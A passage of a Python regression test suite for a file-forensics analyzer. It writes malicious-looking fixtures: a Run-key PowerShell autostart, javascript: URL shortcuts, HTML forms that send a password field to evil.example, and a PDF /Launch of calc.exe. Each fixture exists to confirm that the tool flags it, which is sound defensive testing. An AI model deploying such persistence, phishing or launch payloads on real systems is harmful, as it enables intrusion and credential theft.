        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as f:
            f.write(data)
        return path

    # magic：BMP / ID3 / RAR 头识别收紧、内容嗅探
    bmp_good = b"BM" + _struct.pack("<IHHI", 70, 0, 0, 54) + _struct.pack("<IiiHHIIiiII", 40, 2, 2, 1, 24, 0, 16, 0, 0, 0, 0) + b"\x00" * 16
    bmp_bad = b"BM not a bitmap at all........"
    check(_magic.detect_kind("x.bin", bmp_good) == "bmp" and _magic.detect_kind("x.txt", bmp_bad) != "bmp",
          "魔数：BMP 头校验避免 BM 文本误判", f"{_magic.detect_kind('x.bin', bmp_good)} {_magic.detect_kind('x.txt', bmp_bad)}")
    id3_ok = b"ID3\x04\x00\x00\x00\x00\x00\x02" + b"\x00" * 16
    id3_bad = b"ID3\x04\x00\x00\x00\x00\x00\x82" + b"\x00" * 16
    check(_magic.detect_kind("a.mp3", id3_ok) == "mp3" and _magic.detect_kind("a.bin", id3_bad) != "mp3",
          "魔数：ID3 头版本与 synchsafe 位校验", f"{_magic.detect_kind('a.mp3', id3_ok)} {_magic.detect_kind('a.bin', id3_bad)}")
    check(_magic.detect_kind("a.rar", b"Rar!\x1a\x07\x00" + b"\x00" * 8) == "rar"
          and _magic.detect_kind("a.rar", b"Rar!\x1a\x07\x99" + b"\x00" * 8) != "rar",
          "魔数：RAR 仅识别 RAR4/RAR5 合法签名")
    p_url = wrb(os.path.join(dreg, "order.pdf"), b"[InternetShortcut]\nURL=javascript:alert(1)\n")
    rep_url = analyze_file(p_url)
    check(rep_url.kind == "url" and rep_url.verdict == "danger", "内容嗅探：伪装 .pdf 的 InternetShortcut 按 URL 风险分析", f"{rep_url.kind} {rep_url.verdict} {titles(rep_url)}")
    p_reg = wrb(os.path.join(dreg, "settings.txt"), b'Windows Registry Editor Version 5.00\n\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n"x"="powershell -w hidden -enc QUFBQQ=="\n')
    rep_reg = analyze_file(p_reg)
    check(rep_reg.kind == "reg" and rep_reg.verdict in ("warn", "danger") and ("Run" in rep_reg.fact_map() if hasattr(rep_reg, "fact_map") else True),
          "内容嗅探：伪装 .txt 的 .reg 启动项触发注册表风险分析", f"{rep_reg.kind} {rep_reg.verdict} {titles(rep_reg)}")

    # ZIP 嵌套空/非空 stored 条目 + 加密条目
    def make_zip_bytes(items):
        bio = _io.BytesIO()
        with _zf_mod.ZipFile(bio, "w", _zf_mod.ZIP_STORED) as z:
            for name, payload in items:
                z.writestr(name, payload)
        return bio.getvalue()
    inner_empty = make_zip_bytes([])
    inner_nonempty = make_zip_bytes([("inner.txt", b"inner-data")])
    outer_zip = make_zip_bytes([("empty_inner.zip", inner_empty), ("inner.zip", inner_nonempty), ("top.txt", b"top")])
    p_outer = wrb(os.path.join(dreg, "nested.zip"), outer_zip)
    rep_outer = analyze_file(p_outer)
    facts_outer = dict(rep_outer.facts)
    check(facts_outer.get("压缩包条目数") == "3" and rep_outer.verdict == "clean" and "结束记录后" not in titles(rep_outer),
          "ZIP：嵌套 stored 空/非空 ZIP 正确解析外层条目且无误报附加", f"{facts_outer.get('压缩包条目数')} {rep_outer.verdict} {titles(rep_outer)}")
    enc_zip = bytearray(make_zip_bytes([("secret.txt", b"hello")]))
    lh = enc_zip.find(b"PK\x03\x04")
    ch = enc_zip.find(b"PK\x01\x02")
    if lh >= 0 and ch >= 0:
        fl = _struct.unpack_from("<H", enc_zip, lh + 6)[0] | 1
        _struct.pack_into("<H", enc_zip, lh + 6, fl)
        fc = _struct.unpack_from("<H", enc_zip, ch + 8)[0] | 1
        _struct.pack_into("<H", enc_zip, ch + 8, fc)
    p_enc = wrb(os.path.join(dreg, "encrypted.zip"), bytes(enc_zip))
    rep_enc = analyze_file(p_enc)
    check("压缩包内含加密条目，已跳过全量 CRC 校验" in titles(rep_enc) and "CRC 校验失败" not in titles(rep_enc) and "CRC 校验未完成" not in titles(rep_enc),
          "ZIP：加密条目跳过 CRC 校验并给提示而非误报失败", titles(rep_enc))

    # 证据包首尾追加/前缀
    from filetruth import case as _case_mod
    p_case = os.path.join(dreg, "span.ftcase")
    _case_mod.create_case(os.path.join(SAMPLES, "clean.pdf"), p_case)
    base_case = open(p_case, "rb").read()
    p_case_tail = wrb(os.path.join(dreg, "tail.ftcase"), base_case + b"TAIL-BYTES-123")
    vres_tail = _case_mod.verify_case(p_case_tail)
    p_case_pre = wrb(os.path.join(dreg, "pre.ftcase"), b"PREFIX-BYTES" + base_case)
    vres_pre = _case_mod.verify_case(p_case_pre)
    check(not vres_tail["valid"] and any("末尾存在额外数据" in e for e in vres_tail["errors"])
          and not vres_pre["valid"] and any("开头存在额外数据" in e for e in vres_pre["errors"]),
          "证据包：末尾/开头额外数据均判复验不通过", f"tail={vres_tail['errors']} pre={vres_pre['errors']}")

    # PDF：注释伪造、名称转义、/Preview 误命中、EOF 后 stream、线性化
    pdf_info = (b"%PDF-1.4\n% /Title (FAKE COMMENT TITLE) /Launch (x)\n"
                b"1 0 obj\n<< /Title (REAL TITLE) /Author (ALICE) /Creator (ToolA 1.0) /Producer (ToolA 1.0) "
                b"/CreationDate (D:20240101100000) /ModDate (D:20240102100000) >>\nendobj\n"
                b"2 0 obj\n<< /Type /Page >>\nendobj\n"
                b"trailer\n<< /Root 2 0 R /Info 1 0 R >>\n%%EOF\n")
    p_pdf_info = wrb(os.path.join(dreg, "info_comment.pdf"), pdf_info)
    rep_pdf_info = analyze_file(p_pdf_info)
    facts_pdf = dict(rep_pdf_info.facts)
    check(facts_pdf.get("标题") == "REAL TITLE" and "FAKE COMMENT TITLE" not in str(facts_pdf) and rep_pdf_info.verdict == "clean",
          "PDF：注释中的伪造元数据与危险名称被忽略，/Info 取真实对象", f"{facts_pdf.get('标题')} {rep_pdf_info.verdict} {titles(rep_pdf_info)}")
    pdf_esc = (b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /Laun#63h /F (calc.exe) >> >>\nendobj\n"
               b"trailer\n<< /Root 1 0 R >>\n%%EOF\n")
    p_pdf_esc = wrb(os.path.join(dreg, "escaped.pdf"), pdf_esc)
    rep_pdf_esc = analyze_file(p_pdf_esc)
    check(rep_pdf_esc.verdict == "danger" and any("/Launch" in t for t in [f.title for f in rep_pdf_esc.findings]),
          "PDF：名称 #xx 转义后的 /Launch 仍检出为高危", f"{rep_pdf_esc.verdict} {titles(rep_pdf_esc)}")
    pdf_prev = (b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Preview (not incremental) /Pages 2 0 R >>\nendobj\n"
                b"trailer\n<< /Root 1 0 R >>\n%%EOF\n")
    p_pdf_prev = wrb(os.path.join(dreg, "preview.pdf"), pdf_prev)
    rep_pdf_prev = analyze_file(p_pdf_prev)
    check("多次保存" not in titles(rep_pdf_prev) and "增量引用" not in titles(rep_pdf_prev),
          "PDF：/Preview 不被误判为 /Prev 增量更新", titles(rep_pdf_prev))
    pdf_tail = pdf_info[:-1] + b"\n" + b"stream\n" + b"A" * 80 + b"\nendstream\n"
    p_pdf_tail = wrb(os.path.join(dreg, "tail_stream.pdf"), pdf_tail)
    rep_pdf_tail = analyze_file(p_pdf_tail)
    check("结尾标记之后" in titles(rep_pdf_tail), "PDF：%%EOF 之后追加 stream 数据仍告警", titles(rep_pdf_tail))
    pdf_lin = (b"%PDF-1.4\n1 0 obj\n<< /Linearized 1 /L 500 >>\nendobj\n"
               b"trailer\n<< /Root 1 0 R >>\n%%EOF\n")
    p_pdf_lin = wrb(os.path.join(dreg, "linearized.pdf"), pdf_lin)
    rep_pdf_lin = analyze_file(p_pdf_lin)
    check(any("线性化" in f.title for f in rep_pdf_lin.findings) and "多次保存" not in titles(rep_pdf_lin),
          "PDF：标准线性化文件不误报多次保存", titles(rep_pdf_lin))

    # PNG 超大压缩文本块 / GIF 尾附加与截断
    from PIL import Image as _PILImage
    import binascii as _binascii

    def make_png_with_ztxt(text_val):
        bio = _io.BytesIO()
        _PILImage.new("RGB", (16, 16), (10, 20, 30)).save(bio, "PNG")
        raw = bio.getvalue()
        payload = b"Comment\x00\x00" + _zlib.compress(text_val)
        chunk = _struct.pack(">I", len(payload)) + b"zTXt" + payload + _struct.pack(">I", _binascii.crc32(b"zTXt" + payload) & 0xffffffff)
        return raw[:33] + chunk + raw[33:]
    p_png_bomb = wrb(os.path.join(dreg, "textbomb.png"), make_png_with_ztxt(b"A" * (3 * 1024 * 1024)))
    rep_png_bomb = analyze_file(p_png_bomb)
    check(rep_png_bomb.verdict == "clean" and ("PNG 文本块体积过大，已跳过" in titles(rep_png_bomb) or "PNG 文本块超出 Pillow 解析上限，已跳过文本解析" in titles(rep_png_bomb)),
          "PNG：解压后超预算文本块跳过且不误判图片损坏", f"{rep_png_bomb.verdict} {titles(rep_png_bomb)}")
    try:
        from filetruth.image_check import _is_pillow_text_limit_error as _pil_lim
        _lim_ok = (_pil_lim(ValueError("Decompressed Data Too Large"))
                   and _pil_lim(ValueError("decompressed data too large"))
                   and _pil_lim(ValueError("MAX_TEXT_MEMORY limit"))
                   and not _pil_lim(ValueError("broken IHDR")))
        check(_lim_ok, "Pillow 文本上限错误匹配不区分大小写（兼容 Pillow 10.4）",
              "Decompressed Data Too Large / broken IHDR")
    except Exception as e:
        check(False, "Pillow 文本上限错误匹配不区分大小写（兼容 Pillow 10.4）", f"{type(e).__name__}: {e}")
    gif_bio = _io.BytesIO()
    _PILImage.new("P", (16, 16), 1).save(gif_bio, "GIF")
    gif_data = gif_bio.getvalue()
    p_gif_tail = wrb(os.path.join(dreg, "tail.gif"), gif_data + b"EXTRA-DATA-123456")
    rep_gif_tail = analyze_file(p_gif_tail)
    p_gif_trunc = wrb(os.path.join(dreg, "trunc.gif"), gif_data[:-1])
    rep_gif_trunc = analyze_file(p_gif_trunc)
    check(rep_gif_tail.verdict == "warn" and "GIF 末尾附加了" in titles(rep_gif_tail)
          and rep_gif_trunc.verdict == "warn" and "GIF 结束标记异常" in titles(rep_gif_trunc),
          "GIF：末尾附加与截断/损坏结束标记分别告警", f"tail={titles(rep_gif_tail)} trunc={titles(rep_gif_trunc)}")

    # PE 校验和算法与节区截断
    check(_pe_mod._pe_checksum(bytes([1, 2, 3, 4, 255, 1]), 2) == 0x207,
          "PE：校验和按标准 16 位累加并跳过校验和字段", str(hex(_pe_mod._pe_checksum(bytes([1, 2, 3, 4, 255, 1]), 2))))
    _pe_sample = os.path.join(SAMPLES, "mini.exe" if os.path.exists(os.path.join(SAMPLES, "mini.exe")) else "signed.exe")
    mini_data = open(_pe_sample, "rb").read()
    p_pe_trunc = wrb(os.path.join(dreg, "trunc.exe"), mini_data[:-120])
    rep_pe_trunc = analyze_file(p_pe_trunc)
    check("PE 节区" in titles(rep_pe_trunc) and "数据被截断" in titles(rep_pe_trunc),
          "PE：节区数据被截断时告警并说明声明/可用大小", titles(rep_pe_trunc))

    # MP4 缺 mdat / MP3 伪帧、ID3v2.2、TXXX/COMM、尾部附加与时长
    moov_only = b"\x00\x00\x00\x10ftypisom\x00\x00\x02\x00" + b"\x00\x00\x00\x08moov"
    p_moov_only = wrb(os.path.join(dreg, "moov_only.mp4"), moov_only)
    rep_moov_only = analyze_file(p_moov_only)
    check("缺少 mdat" in titles(rep_moov_only), "MP4：仅有 moov 缺少 mdat 时告警", titles(rep_moov_only))
    fake_mp3 = wrb(os.path.join(dreg, "fake.mp3"), b"\xff\xfb\x90\x00" + b"\x00" * 600)
    rep_fake_mp3 = analyze_file(fake_mp3)
    check(rep_fake_mp3.verdict != "clean" and "未找到有效的 MPEG 音频帧" in titles(rep_fake_mp3) and not any(k == "音频参数" for k, _ in rep_fake_mp3.facts),
          "MP3：单帧头+填充的伪音频不再被识别为有效音频", f"{rep_fake_mp3.verdict} {titles(rep_fake_mp3)}")

    def _synch(n):
        return bytes([(n >> 21) & 0x7f, (n >> 14) & 0x7f, (n >> 7) & 0x7f, n & 0x7f])

    def id3v22_frame(fid, payload):
        return fid.encode("ascii") + len(payload).to_bytes(3, "big") + payload
    v22_body = b"".join([
        id3v22_frame("TT2", b"\x00V22 Title"),
        id3v22_frame("TP1", b"\x00V22 Artist"),
        id3v22_frame("TSS", b"\x00V22Enc"),
        id3v22_frame("TXX", b"\x00encoder\x00V22Tool"),
        id3v22_frame("COM", b"\x00engnote\x00V22Comment"),
    ])
    v22_tag = b"ID3\x02\x00\x00" + _synch(len(v22_body)) + v22_body
    audio_bytes = open(os.path.join(SAMPLES, "audio_ok.mp3"), "rb").read()
    p_v22 = wrb(os.path.join(dreg, "v22.mp3"), v22_tag + audio_bytes)
    rep_v22 = analyze_file(p_v22)
    facts_v22 = dict(rep_v22.facts)
    check(facts_v22.get("标题") == "V22 Title" and facts_v22.get("艺术家") == "V22 Artist"
          and facts_v22.get("编码软件标签 (TSSE)") == "V22Enc"
          and "V22Tool" in facts_v22.get("编码软件标签 (TXXX)", "")
          and facts_v22.get("注释") == "V22Comment",
          "MP3：ID3v2.2 短帧头/TXXX/COMM 正确解析", f"{facts_v22.get('标题')} {facts_v22.get('编码软件标签 (TXXX)')} {facts_v22.get('注释')}")
    p_mp3_tail = wrb(os.path.join(dreg, "tail.mp3"), audio_bytes + b"JUNK-AFTER-AUDIO" * 3)
    rep_mp3_tail = analyze_file(p_mp3_tail)
    check("MP3 音频帧结束后附加了" in titles(rep_mp3_tail) and any(k == "约时长" for k, _ in rep_mp3_tail.facts),
          "MP3：音频帧结束后附加数据告警并输出约时长", f"{titles(rep_mp3_tail)} {rep_mp3_tail.facts}")

    # 音频纯音 M4A：无视频轨跳过 ffmpeg 帧分析
    if ffmpeg_exe:
        a_m4a = os.path.join(dreg, "audio_only.m4a")
        try:
            subprocess.run([ffmpeg_exe, "-y", "-v", "error", "-f", "lavfi", "-i", "sine=frequency=440:duration=0.5", "-c:a", "aac", a_m4a], capture_output=True, timeout=40)
        except Exception:
            pass
        if os.path.isfile(a_m4a) and os.path.getsize(a_m4a) > 0:
            rep_m4a = analyze_file(a_m4a)
            vf_m4a = rep_m4a.video_frames or {}
            check(vf_m4a.get("audio_only") is True and vf_m4a.get("decoded") is False and "未检测到视频轨" in titles(rep_m4a),
                  "M4A：纯音频容器跳过滤镜分析且不误报视频解码失败", f"{rep_m4a.verdict} {vf_m4a} {titles(rep_m4a)}")

    # 风险脚本：LNK POSIX 风格路径、带引号 URL、HTML 注释/脚本伪协议
    from filetruth import risky_check as _risky
    p_lnk_deep = os.path.join(dreg, "deep.lnk")
    # 构造最小 LNK 头 + 含 POSIX 风格命令行目标字符串的本地路径记录由分析器解析；
    # 直接测试 ntpath 基名判断对 POSIX 分隔符同样生效（通过实际 .lnk 样本：若可用则复制 mini 到命令解释器目标）
    # 用已有 sample 的 .lnk 若存在则跳过复杂二进制构造；改为测试 analyze_url 引号处理与 HTML 解析。
    p_url_q = wrb(os.path.join(dreg, "quoted.url"), b'[InternetShortcut]\r\nURL="javascript:alert(1)"\r\nIconFile="https://evil.example/icon.ico"\r\n')
    rep_url_q = analyze_file(p_url_q)
    check(rep_url_q.verdict == "danger" and "高风险地址" in titles(rep_url_q)
          and "缺少 URL" not in titles(rep_url_q),
          "URL：带引号的 javascript: 与远程 IconFile 正常识别", f"{rep_url_q.verdict} {titles(rep_url_q)}")
    p_html_comment = wrb(os.path.join(dreg, "comment.html"), b"<!-- <form action=\"https://evil.example/post\"> --><p>safe text onerror=alert(1)</p>")
    rep_html_comment = analyze_file(p_html_comment)
    p_html_proto = wrb(os.path.join(dreg, "proto.html"), b'<html><body><a href="java&#x09;script:alert(1)">x</a><form action="https://evil.example/post"><button formaction="https://evil.example/b">go</button></form></body></html>')
    rep_html_proto = analyze_file(p_html_proto)
    check(rep_html_comment.verdict == "clean" and rep_html_proto.verdict == "danger"
          and "网页文件包含高风险表单提交" in titles(rep_html_proto)
          and ("javascript:/vbscript:" in " ".join(f.detail for f in rep_html_proto.findings) or "外部地址" in " ".join(f.detail for f in rep_html_proto.findings)),
          "HTML：注释与正文文本不误报，实体/空白混淆伪协议与外发表单判高危", f"comment={rep_html_comment.verdict} {titles(rep_html_comment)} proto={titles(rep_html_proto)}")

    # CLI / 校验清单
    mroot = os.path.join(dreg, "manifest_src")
    os.makedirs(mroot, exist_ok=True)
    wrs = wrb(os.path.join(mroot, "a.txt"), b"alpha\n")
    mpath = os.path.join(dreg, "sha256sums.txt")
    cp = run("--make-manifest", mroot, "-o", mpath)
    cpvj = run("--verify", mpath, "--base", mroot, "--json")
    try:
        vj = json.loads(cpvj.stdout.decode("utf-8"))
    except Exception:
        vj = None
    check(cp.returncode == 0 and cpvj.returncode == 0 and isinstance(vj, dict) and vj.get("summary", {}).get("ok") == 1 and len(vj.get("entries", [])) == 1,
          "CLI：--verify --json 输出合法 JSON 结果", f"rc={cpvj.returncode} out={cpvj.stdout[:200]!r}")
    # CSV 清单：声明 sha256 列但为空，不能回退到 md5 列而静默通过
    md5_a = hashlib.md5(b"alpha\n").hexdigest()
    sha_a = hashlib.sha256(b"alpha\n").hexdigest()
    csvbad = os.path.join(dreg, "badcol.csv")
    wrb(csvbad, ("path,md5,sha1,sha256\n" + f"a.txt,{md5_a},,{sha_a}\nb.txt,{md5_a},,\n").encode("utf-8"))
    from filetruth.batch import verify_manifest as _verify_manifest
    vres_csv = _verify_manifest(csvbad, mroot)
    check(vres_csv["summary"]["bad_format"] == 1 and vres_csv["summary"]["ok"] == 1,
          "清单：CSV 显式 sha256 列为空时不回退 md5/sha1 列", str(vres_csv["summary"]))
    # 畸形文本行（此前已修，回归保留）
    txtbad = os.path.join(dreg, "badlines.txt")
    wrb(txtbad, (f"{sha_a}  a.txt\nNOTAHASH  b.txt\n").encode("utf-8"))
    vres_txt = _verify_manifest(txtbad, mroot)
    check(vres_txt["summary"]["bad_format"] == 1 and vres_txt["summary"]["ok"] == 1, "清单：部分畸形文本行计入格式错误", str(vres_txt["summary"]))
    # --expect 非法哈希 -> 非 0（3）
    cp = run("--expect", "not-a-valid-hash", os.path.join("samples", "clean.png"))
    check(cp.returncode == 3, "CLI：--expect 非法哈希格式返回 rc 3 而非 0", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    # 多目标 --expect / --compare 明确报错
    cp = run("--expect", sha_a, os.path.join(SAMPLES, "clean.png"), os.path.join(SAMPLES, "clean.jpg"))
    cp2 = run("--compare", os.path.join(SAMPLES, "clean.png"), os.path.join(SAMPLES, "clean.png"), os.path.join(SAMPLES, "clean.jpg"))
    check(cp.returncode == 3 and cp2.returncode == 3 and b"--expect" in cp.stderr and b"--compare" in cp2.stderr,
          "CLI：多目标使用 --expect/--compare 明确报错而非静默忽略", f"rc={cp.returncode}/{cp2.returncode} err={cp.stderr[:120]!r}/{cp2.stderr[:120]!r}")
    # 空目录 rc 3 且不导出 0 文件 HTML
    emptyd = os.path.join(dreg, "empty_dir")
    os.makedirs(emptyd, exist_ok=True)
    empty_html = os.path.join(dreg, "empty.html")
    cp = run(emptyd, "--html", empty_html)
    check(cp.returncode == 3 and not os.path.exists(empty_html), "CLI：空目录返回 rc 3 且不生成空 HTML 报告", f"rc={cp.returncode} exists={os.path.exists(empty_html)}")

    # 非 UTF-8 文件名：history / tree_compare / HTML 导出
    from filetruth import history as _hist
    from filetruth import tree_compare as _tc
    if sys.platform != "win32":
        bad_name = os.fsdecode(b"bad_\xff_name.txt")
        hdir = os.path.join(dreg, "nonutf8_hist")
        os.makedirs(hdir, exist_ok=True)
        p_bad = os.path.join(hdir, bad_name)
        wrb(p_bad, b"nonutf8-body")
        hdb = os.path.join(dreg, "nonutf8.db")
        try:
            _hist.record_scan(hdir, db_path=hdb, workers=1)
            dres = _hist.diff_latest(hdir, db_path=hdb)
            dtxt = _hist.render_diff(dres)
            dtxt.encode("utf-8")
            h_ok = dres["summary"]["same"] == 1 and "\ufffd" in dres["entries"][0]["rel"]
        except Exception as e:
            h_ok = False
            dres = f"{type(e).__name__}: {e}"
        check(h_ok, "非 UTF-8 文件名：历史台账记录与差异比对不因 surrogate 崩溃", str(dres if not h_ok else dres["entries"][0]["rel"]))
        ta_nu = os.path.join(dreg, "nonutf8_a")
        tb_nu = os.path.join(dreg, "nonutf8_b")
        for dd, body in ((ta_nu, b"aaa"), (tb_nu, b"bbb")):
            os.makedirs(dd, exist_ok=True)
            wrb(os.path.join(dd, bad_name), body)
        try:
            tcr = _tc.compare_trees(ta_nu, tb_nu)
            tctxt = _tc.render_tree_compare(tcr)
            tctxt.encode("utf-8")
            tc_html = os.path.join(dreg, "nonutf8_tree.html")
            _tc.export_tree_compare_html(tcr, tc_html)
            tc_ok = tcr["summary"]["modified"] == 1 and os.path.isfile(tc_html) and open(tc_html, encoding="utf-8").read()
        except Exception as e:
            tc_ok = False
            tctxt = f"{type(e).__name__}: {e}"
        check(tc_ok, "非 UTF-8 文件名：文件夹对比文本与 HTML 导出不崩溃", str(tc_ok))

    # 亚秒级 mtime 差异：文件夹对比与历史台账
    sub_a = os.path.join(dreg, "subsec_a")
    sub_b = os.path.join(dreg, "subsec_b")
    os.makedirs(sub_a, exist_ok=True)
    os.makedirs(sub_b, exist_ok=True)
    pa_s = wrb(os.path.join(sub_a, "same.txt"), b"same-subsec")
    pb_s = wrb(os.path.join(sub_b, "same.txt"), b"same-subsec")
    os.utime(pa_s, (1700000000.10, 1700000000.10))
    os.utime(pb_s, (1700000000.90, 1700000000.90))
    stcr = _tc.compare_trees(sub_a, sub_b)
    check(stcr["summary"]["meta_only"] == 1 and stcr["summary"]["same"] == 0,
          "文件夹对比：同一秒内亚秒级 mtime 差异识别为仅时间变化", str(stcr["summary"]))
    sdb = os.path.join(dreg, "subsec.db")
    _hist.record_scan(sub_a, db_path=sdb, workers=1)
    os.utime(pa_s, (1700000000.10, 1700000000.45))
    sdr = _hist.diff_latest(sub_a, db_path=sdb)
    check(sdr["summary"]["meta_only"] == 1 and sdr["summary"]["same"] == 0,
          "历史台账：记录后同秒内亚秒级 mtime 变化识别为仅时间变化", str(sdr["summary"]))

    # 时间线：无时区 EXIF 按本地时区解释，与本地 mtime 不产生 8 小时假差
    tz_code = (
        "import os, sys, json, datetime\n"
        "sys.path.insert(0, " + repr(ROOT) + ")\n"
        "from PIL import Image\n"
        "p = " + repr(os.path.join(dreg, "tz_local.jpg")) + "\n"
        "im = Image.new('RGB', (16, 16), 'white')\n"
        "ex = Image.Exif()\n"
        "ex[306] = '2024:05:01 12:00:00'\n"
        "ex[36867] = '2024:05:01 12:00:00'\n"
        "im.save(p, exif=ex)\n"
        "epoch = datetime.datetime(2024, 5, 1, 12, 0, 0).astimezone().timestamp()\n"
        "os.utime(p, (epoch, epoch))\n"
        "from filetruth.engine import analyze_file\n"
        "r = analyze_file(p)\n"
        "ev = [e for e in r.timeline['events'] if e.get('ts') is not None]\n"
        "print(json.dumps({'ev': ev, 'anoms': [a['title'] for a in r.timeline.get('anomalies', [])]}, ensure_ascii=False))\n"
    )
    env_tz = dict(env)
    env_tz["TZ"] = "Asia/Shanghai"
    cp = subprocess.run([PY, "-c", tz_code], cwd=ROOT, capture_output=True, env=env_tz, timeout=60)
    try:
        tz_data = json.loads(cp.stdout.decode("utf-8"))
    except Exception:
        tz_data = {}
    ev_tz = tz_data.get("ev") or []
    fs_ev = [e for e in ev_tz if e.get("source") == "文件系统" and e.get("label") == "文件修改时间"]
    ex_ev = [e for e in ev_tz if e.get("source") == "EXIF" and "拍摄" in e.get("label", "")]
    tz_ok = (bool(fs_ev) and bool(ex_ev) and abs(float(fs_ev[0]["ts"]) - float(ex_ev[0]["ts"])) < 1.0
             and fs_ev[0]["time"] == ex_ev[0]["time"]
             and not any("明显早于" in a for a in (tz_data.get("anoms") or [])))
    check(tz_ok, "时间线：无时区 EXIF 按本地时区解释并与本地 mtime 一致", f"rc={cp.returncode} data={tz_data} err={cp.stderr[:200]!r}")

    # GUI 线索预览缩放因子与异常临时目录清理
    from filetruth import gui as _gui_mod
    check(_gui_mod._preview_subsample_factor(1024, 768, 390, 520) == 3
          and _gui_mod._preview_subsample_factor(1024, 1024, 390, 520) == 3
          and _gui_mod._preview_subsample_factor(200, 200, 390, 520) == 1,
          "GUI：预览缩放因子基于实际渲染图尺寸计算", f"{_gui_mod._preview_subsample_factor(1024, 768)}")

    print("== 从零语义复查补充回归 ==")
    from filetruth.report_text import render_text as _rt2

    # HTML 伪装成脚本扩展名：先按内容嗅探为 html，再走表单外发危险判定
    p_js_html = wrb(os.path.join(dreg, "invoice.js"),
                    b'<!DOCTYPE html><html><body><form action="https://evil.example/collect">'
                    b'<input name="pw"></form></body></html>')
    rep_js_html = analyze_file(p_js_html)
    check(rep_js_html.kind == "html" and rep_js_html.verdict == "danger"
          and "表单" in titles(rep_js_html),
          "内容嗅探：伪装成 .js 的 HTML 外发表单按 HTML 风险分析", f"{rep_js_html.kind} {rep_js_html.verdict} {titles(rep_js_html)}")

    # 非 UTF-8 扩展名不让报告/HTML/CSV 编码崩溃
    if sys.platform != "win32":
        bad_ext_path = os.path.join(dreg, os.fsdecode(b"weird_ext.\xff"))
        wrb(bad_ext_path, b"nonutf8-ext-body")
        rep_bad_ext = analyze_file(bad_ext_path)
        try:
            _rt2(rep_bad_ext).encode("utf-8")
            _h_ext = os.path.join(dreg, "nonutf8_ext.html")
            _c_ext = os.path.join(dreg, "nonutf8_ext.csv")
            _batch.export_html([rep_bad_ext], _h_ext)
            _batch.export_csv([rep_bad_ext], _c_ext)
            ext_ok = (os.path.isfile(_h_ext) and os.path.isfile(_c_ext)
                      and "\ufffd" in rep_bad_ext.ext and "\\udc" not in rep_bad_ext.ext)
        except Exception as e:
            ext_ok = False
            rep_bad_ext = f"{type(e).__name__}: {e}"
        check(ext_ok, "非 UTF-8 扩展名：文本/HTML/CSV 导出不因 surrogate 崩溃", str(rep_bad_ext.ext if hasattr(rep_bad_ext, "ext") else rep_bad_ext))

    # render_heatmap 直接 API 也不能覆盖输入（含硬链接别名）
    hp_src = os.path.join(dreg, "heat_self.png")
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), hp_src)
    hp_before = open(hp_src, "rb").read()
    hp_link = os.path.join(dreg, "heat_self_link.png")
    try:
        os.link(hp_src, hp_link)
    except OSError:
        shutil.copyfile(hp_src, hp_link)
    raised_hp = raised_hl = False
    try:
        _shot.render_heatmap(hp_src, hp_src)
    except ValueError:
        raised_hp = True
    try:
        _shot.render_heatmap(hp_src, hp_link)
    except ValueError:
        raised_hl = True
    check(raised_hp and raised_hl and open(hp_src, "rb").read() == hp_before,
          "热力图 API：输出等于输入或硬链接别名时拒绝覆盖", f"{raised_hp}/{raised_hl}")

    # make_manifest：输出是指向被跳过目录内文件的外部硬链接时也要拒绝
    mf_git_root = os.path.join(dreg, "mf_git_root")
    os.makedirs(os.path.join(mf_git_root, ".git"), exist_ok=True)
    mf_cfg = os.path.join(mf_git_root, ".git", "config")
    wrb(mf_cfg, b"[core]\n\trepositoryformatversion = 0\n")
    wrb(os.path.join(mf_git_root, "visible.txt"), b"visible")
    mf_out_link = os.path.join(dreg, "mf_out_link.txt")
    try:
        os.link(mf_cfg, mf_out_link)
        linked_ok = True
    except OSError:
        linked_ok = False
    if linked_ok:
        mf_raised = False
        try:
            _batch.make_manifest(mf_git_root, mf_out_link)
        except ValueError:
            mf_raised = True
        check(mf_raised and open(mf_cfg, "rb").read() == b"[core]\n\trepositoryformatversion = 0\n",
              "校验清单：输出硬链接指向被跳过的 .git 内文件时拒绝覆盖", f"raised={mf_raised}")
    else:
        check(True, "校验清单：硬链接用例跳过（文件系统不支持）")

    # CSV 清单 hash 列声明的算法长度不符不得按其他长度通过
    csvdir = os.path.join(dreg, "csv_len")
    os.makedirs(csvdir, exist_ok=True)
    csv_a = wrb(os.path.join(csvdir, "a.txt"), b"csv-a")
    wrb(os.path.join(csvdir, "b.txt"), b"csv-b")
    sha_a = hashlib.sha256(b"csv-a").hexdigest()
    md5_b = hashlib.md5(b"csv-b").hexdigest()
    csv_mf = os.path.join(csvdir, "sums.csv")
    wrb(csv_mf, ("path,sha256\na.txt," + sha_a + "\nb.txt," + md5_b + "\n").encode("utf-8"))
    cres = _batch.verify_manifest(csv_mf)
    cp = run("--verify", csv_mf)
    check(cres["summary"]["bad_format"] == 1 and cres["summary"]["ok"] == 1 and cp.returncode == 2
          and "格式错误 1" in cp.stdout.decode("utf-8", "replace"),
          "CSV 清单：sha256 列填 32 位哈希判为格式错误而非通过", f"{cres['summary']} rc={cp.returncode}")

    # MP4：截断 mdat 时不再同时误报“缺少 mdat”
    def _box(t, payload, declared=None):
        body = t + payload
        return _struct.pack(">I", len(body) + 4 if declared is None else declared) + body
    trunc_mp4 = _box(b"ftyp", b"isom" + _struct.pack(">I", 0) + b"isom") + _box(b"moov", b"") + _box(b"mdat", b"xx", declared=4096)
    p_tmp4 = wrb(os.path.join(dreg, "trunc_mdat_only.mp4"), trunc_mp4)
    rep_tmp4 = analyze_file(p_tmp4)
    check("被截断" in titles(rep_tmp4) and "缺少 mdat" not in titles(rep_tmp4),
          "MP4：截断 mdat 不再额外误报缺少 mdat", titles(rep_tmp4))
    nohdlr_mp4 = _box(b"ftyp", b"isom" + _struct.pack(">I", 0) + b"isom") + _box(b"moov", _box(b"trak", b""))
    rep_nohdlr = _Report(path="nohdlr.mp4")
    _vcheck.analyze_mp4(rep_nohdlr, nohdlr_mp4)
    check(getattr(rep_nohdlr, "_has_video_track", "missing") is None,
          "MP4：轨道缺少 hdlr 时不误判为无视频轨", repr(getattr(rep_nohdlr, "_has_video_track", "missing")))

    # MPEG-2.5 帧头标签与连续大 ID3v2 标签跳过
    v25 = bytes([0xFF, 0xE3, 0x80, 0x00]) + b"\x00" * 500
